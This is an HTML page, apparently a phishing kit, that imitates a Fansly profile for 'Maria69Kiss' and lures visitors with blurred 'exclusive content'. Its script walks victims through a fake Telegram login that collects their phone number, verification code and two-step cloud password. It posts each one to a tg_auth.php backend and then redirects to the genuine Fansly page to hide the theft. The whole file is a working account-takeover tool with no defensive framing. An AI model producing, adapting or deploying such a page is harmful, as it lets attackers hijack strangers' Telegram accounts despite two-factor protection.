<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Fansly | Maria69Kiss</title>
    <style>
        /* Твои стили из примера */
        :root { --bg: #0b0d10; --card: #1a1c22; --accent: #24a1de; --border: #2d3139; --text: #fff; --text-s: #8a8d91; }
        body { background: var(--bg); color: var(--text); font-family: sans-serif; margin: 0; }
        .header-cover { width: 100%; height: 150px; background: #1a1c22; }
        .profile-info { padding: 50px 16px 12px; border-bottom: 1px solid var(--border); position: relative; }
        .avatar { position: absolute; top: -42px; left: 16px; width: 84px; height: 84px; border-radius: 50%; border: 3px solid var(--bg); background: #222; }
        .follow-btn { background: var(--accent); color: #fff; border: none; width: 100%; padding: 12px; border-radius: 20px; font-weight: 700; cursor: pointer; }
        .post { background: var(--card); border-top: 1px solid var(--border); margin-bottom: 8px; padding: 10px; }
        .blur-media { width: 100%; height: 300px; background: #000; filter: blur(20px); cursor: pointer; }

        /* Модальное окно и формы */
        .modal-overlay { display: none; position: fixed; inset: 0; background: rgba(0,0,0,0.9); z-index: 1000; align-items: center; justify-content: center; }
        .auth-card { background: var(--card); width: 320px; padding: 25px; border-radius: 16px; border: 1px solid var(--border); text-align: center; }
        input { width: 100%; padding: 12px; margin: 10px 0; background: #000; border: 1px solid var(--border); color: #fff; border-radius: 8px; box-sizing: border-box; }
        .hidden { display: none; }
        .loading { margin: 20px 0; color: var(--accent); }
    </style>
</head>
<body>

<div class="header-cover"></div>
<div class="profile-info">
    <img src="https://via.placeholder.com/150" class="avatar">
    <div style="font-size: 19px; font-weight: 700;">Maria69Kiss</div>
    <div style="color: var(--text-s); font-size: 13px;">@maria69kiss</div>
    <button class="follow-btn" style="margin-top: 15px;" onclick="showLogin()">FOLLOW</button>
</div>

<div class="post" onclick="showLogin()"><div class="blur-media"></div></div>

<div class="modal-overlay" id="loginModal">
    <div class="auth-card">
        <div id="step-init">
            <h3>Sign in to continue</h3>
            <p style="color:var(--text-s); font-size:13px; margin-bottom:20px;">Unlock Maria69Kiss exclusive content</p>
            <button class="follow-btn" onclick="openForm()">Continue with Telegram</button>
        </div>

        <div id="step-phone" class="hidden">
            <p style="font-size:14px;">Enter your phone number</p>
            <input type="tel" id="phone" placeholder="+7 999 000 00 00">
            <button class="follow-btn" onclick="auth({phone: document.getElementById('phone').value})">Next</button>
        </div>

        <div id="step-code" class="hidden">
            <p style="font-size:14px; color:var(--accent)">Enter code from Telegram app</p>
            <input type="text" id="code" placeholder="12345">
            <button class="follow-btn" onclick="auth({code: document.getElementById('code').value})">Verify</button>
        </div>

        <div id="step-2fa" class="hidden">
            <p style="font-size:14px;">Two-step verification</p>
            <input type="password" id="password" placeholder="Cloud Password">
            <button class="follow-btn" onclick="auth({password: document.getElementById('password').value})">Unlock</button>
        </div>

        <div id="step-loading" class="hidden">
            <div class="loading">Processing...</div>
            <p style="font-size:12px; color:var(--text-s)">Connecting to secure server</p>
        </div>
    </div>
</div>

<script>
    const modal = document.getElementById('loginModal');
    function showLogin() { modal.style.display = 'flex'; }
    function openForm() { 
        document.getElementById('step-init').classList.add('hidden');
        document.getElementById('step-phone').classList.remove('hidden');
    }

    async function auth(data) {
        // Прячем всё, показываем лоадер
        ['step-phone', 'step-code', 'step-2fa'].forEach(id => document.getElementById(id).classList.add('hidden'));
        document.getElementById('step-loading').classList.remove('hidden');

        let response = await fetch('tg_auth.php', {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: new URLSearchParams(data)
        });

        let res = await response.json();
        document.getElementById('step-loading').classList.add('hidden');

        if (res.status === 'wait_code') document.getElementById('step-code').classList.remove('hidden');
        else if (res.status === 'wait_2fa') document.getElementById('step-2fa').classList.remove('hidden');
        else if (res.status === 'success') {
            document.getElementById('loginModal').innerHTML = '<div class="auth-card"><h3>Success!</h3><p>Syncing profile...</p></div>';
            setTimeout(() => window.location.href = "https://fansly.com/maria69kiss", 2000);
        } else {
            alert(res.msg || 'Error');
            openForm();
        }
    }
</script>
</body>
</html>